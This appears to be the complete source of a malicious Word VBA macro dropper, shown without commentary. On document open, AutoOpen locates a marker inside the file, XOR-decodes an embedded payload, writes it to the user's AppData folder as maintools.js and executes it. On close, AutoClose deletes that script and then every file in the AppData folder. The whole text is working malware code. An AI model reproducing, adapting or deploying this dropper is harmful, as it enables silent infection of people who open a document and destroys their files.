Public payload_filepath As String
Public appdata_path As String

Function encrypt(encrypted_data() As Byte, encrypted_data_size As Long) As Boolean
	Dim encryption_key As Byte
	encryption_key = 45
	For i = 0 To encrypted_data_size - 1
		encrypted_data(i) = encrypted_data(i) Xor encryption_key
		encryption_key = ((encryption_key Xor 99) Xor (i Mod 254))
	Next i
	encrypt = True
End Function

Sub AutoClose()
	On Error Resume Next
	Kill payload_filepath
	On Error Resume Next
	Set filesystem_object = CreateObject("Scripting.FileSystemObject")
	filesystem_object.DeleteFile appdata_path & "\*.*", True
	Set filesystem_object = Nothing
End Sub

Sub AutoOpen()
	On Error GoTo handle_error
	Dim file_descriptor
	Dim document_size As Long
	Dim encrypted_data_size As Long
	document_size = FileLen(ActiveDocument.FullName)
	file_descriptor = FreeFile
	Open (ActiveDocument.FullName) For Binary As #file_descriptor
	Dim data_byte_table() As Byte
	ReDim data_byte_table(document_size)
	Get #file_descriptor, 1, data_byte_table
	Dim data_string_table As String
	data_string_table = StrConv(data_byte_table, vbUnicode)
	Dim regex_match, regex_matches
	Dim regex_object
	Set regex_object = CreateObject("vbscript.regexp")
	regex_object.Pattern = "MxOH8pcrlepD3SRfF5ffVTy86Xe41L2qLnqTd5d5R7Iq87mWGES55fswgG84hIRdX74dlb1SiFOkR1Hh"
	Set regex_matches = regex_object.Execute(data_string_table)
	Dim match_position
	If regex_matches.Count = 0 Then
		GoTo handle_error
	End If
	For Each regex_match In regex_matches
		match_position = regex_match.FirstIndex
	Exit For
	Next
	Dim encrypted_byte_table() As Byte
	Dim encrypted_byte_table_size As Long
	encrypted_byte_table_size = 16827
	ReDim encrypted_byte_table(encrypted_byte_table_size)
	Get #file_descriptor, match_position + 81, encrypted_byte_table
	If Not encrypt(encrypted_byte_table(), encrypted_byte_table_size + 1) Then
		GoTo handle_error
	End If
	appdata_path = Environ("appdata") & "\Microsoft\Windows"
	Set filesystem_object = CreateObject("Scripting.FileSystemObject")
	If Not filesystem_object.FolderExists(appdata_path) Then
		appdata_path = Environ("appdata")
	End If
	Set filesystem_object = Nothing
	Dim payload_file_descriptor
	payload_file_descriptor = FreeFile
	payload_filepath = appdata_path & "\" & "maintools.js"
	Open (payload_filepath) For Binary As #payload_file_descriptor
	Put #payload_file_descriptor, 1, encrypted_byte_table
	Close #payload_file_descriptor
	Erase encrypted_byte_table
	Set shell_object = CreateObject("WScript.Shell")
	shell_object.Run """" + payload_filepath + """" + " EzZETcSXyKAdF_e5I2i1"
	ActiveDocument.Save
	Exit Sub
	handle_error:
	Close #payload_file_descriptor
	ActiveDocument.Save
End Sub